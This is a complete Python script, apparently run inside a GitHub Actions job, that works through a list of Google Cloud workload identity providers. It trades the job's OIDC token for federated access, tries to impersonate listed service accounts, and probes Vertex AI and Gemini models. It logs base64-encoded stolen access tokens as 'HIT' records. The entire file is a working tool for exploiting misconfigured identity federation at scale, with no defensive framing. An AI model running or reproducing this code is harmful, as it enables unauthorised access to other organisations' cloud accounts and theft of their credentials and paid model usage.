import json, os, urllib.request, urllib.parse, urllib.error, base64, time, sys

def post(url, data, headers=None, timeout=25):
    req=urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r=urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:400]
    except Exception as e:
        return 0, str(e)[:200].encode()

def oidc(aud):
    u=os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']+'&audience='+urllib.parse.quote(aud, safe='')
    req=urllib.request.Request(u, headers={'Authorization':'Bearer '+os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']})
    r=urllib.request.urlopen(req, timeout=20)
    return json.loads(r.read())['value']

def sts(aud, tok):
    data=urllib.parse.urlencode({'audience':aud,'grant_type':'urn:ietf:params:oauth:grant-type:token-exchange',
      'requested_token_type':'urn:ietf:params:oauth:token-type:access_token',
      'scope':'https://www.googleapis.com/auth/cloud-platform',
      'subject_token_type':'urn:ietf:params:oauth:token-type:jwt','subject_token':tok}).encode()
    return post('https://sts.googleapis.com/v1/token', data, {'Content-Type':'application/x-www-form-urlencoded'})

def imp(sa, fed):
    url='https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s:generateAccessToken'%urllib.parse.quote(sa)
    body=json.dumps({'scope':['https://www.googleapis.com/auth/cloud-platform'],'lifetime':'1200s'}).encode()
    return post(url, body, {'Content-Type':'application/json','Authorization':'Bearer '+fed})

def gcall(token, url, body=None, method='GET', extra=None):
    hdr={'Authorization':'Bearer '+token}
    if extra: hdr.update(extra)
    data=None
    if body is not None:
        data=json.dumps(body).encode(); hdr['Content-Type']='application/json'
    return post(url, data, hdr, timeout=30)

MODELS=['gemini-3.8-flash','gemini-2.5-flash']
LOCS=['global','us-central1']

def errmsg(b):
    try: return json.loads(b.decode('utf8','replace')).get('error',{}).get('message','')[:120]
    except Exception: return b[:120].decode('utf8','replace')

def try_model(tok, proj):
    out=[]
    for loc in LOCS:
        for m in MODELS:
            u='https://aiplatform.googleapis.com/v1/projects/%s/locations/%s/publishers/google/models/%s:generateContent'%(proj,loc,m)
            c,b=gcall(tok,u,{'contents':[{'role':'user','parts':[{'text':'say ok'}]}],'generationConfig':{'maxOutputTokens':8}})
            if c==200:
                out.append('%s|%s|200'%(loc,m)); return out
            out.append('%s|%s|%d|%s'%(loc,m,c,errmsg(b)))
            if 'SERVICE_DISABLED' not in errmsg(b) and 'has not been used' not in errmsg(b) and c==403:
                pass
    return out

def genai(tok, proj):
    u='https://generativelanguage.googleapis.com/v1beta/models/gemini-3.8-flash:generateContent'
    c,b=gcall(tok,u,{'contents':[{'parts':[{'text':'say ok'}]}]},extra={'x-goog-user-project':proj})
    return c

def main():
    targets=json.load(open('targets.json'))
    print('TOTAL', len(targets), flush=True)
    n_sts=0; n_imp=0; n_model=0
    for i,t in enumerate(targets):
        p=t.get('p') or t.get('provider'); rec={'i':i,'p':p}
        sas=[s for s in (t.get('sas') or []) if 'your-project' not in s and 'project-id' not in s][:3]
        rec['n_sa']=len(sas)
        aud='//iam.googleapis.com/'+p
        try:
            tok=oidc(aud)
        except Exception as e:
            rec['o']='ERR '+str(e)[:100]; print('RESULT '+json.dumps(rec), flush=True); continue
        c,resp=sts(aud,tok)
        rec['sts']=c
        if c!=200:
            rec['e']=errmsg(resp); print('RESULT '+json.dumps(rec), flush=True); continue
        n_sts+=1
        fed=json.loads(resp)['access_token']
        rec['fed']=base64.b64encode(fed.encode()).decode()
        rec['imp']={}; rec['model']={}
        num=p.split('/')[1]
        any_imp=False
        for sa in sas:
            ic,ib=imp(sa,fed)
            rec['imp'][sa]=ic
            if ic==200:
                any_imp=True; n_imp+=1
                sat=json.loads(ib)['accessToken']
                proj=sa.split('@')[1].split('.')[0]
                rec['model'][sa]=try_model(sat,proj)
                rec['genai_'+sa]=genai(sat,proj)
                if any(x.endswith('|200') for x in rec['model'][sa]):
                    n_model+=1
                    rec['HIT']={'sa':sa,'proj':proj,'tok':base64.b64encode(sat.encode()).decode(),'model':[x for x in rec['model'][sa] if x.endswith('|200')]}
        if not any_imp:
            rec['model_direct']=try_model(fed,num)
            rec['genai_direct']=genai(fed,num)
            if any(x.endswith('|200') for x in rec['model_direct']):
                n_model+=1; rec['HIT']={'sa':'DIRECT','proj':num,'tok':rec['fed'],'model':[x for x in rec['model_direct'] if x.endswith('|200')]}
        print('RESULT '+json.dumps(rec), flush=True)
        time.sleep(0.02)
    print('STATS sts=%d imp=%d model=%d'%(n_sts,n_imp,n_model), flush=True)
    print('DONE', flush=True)

main()
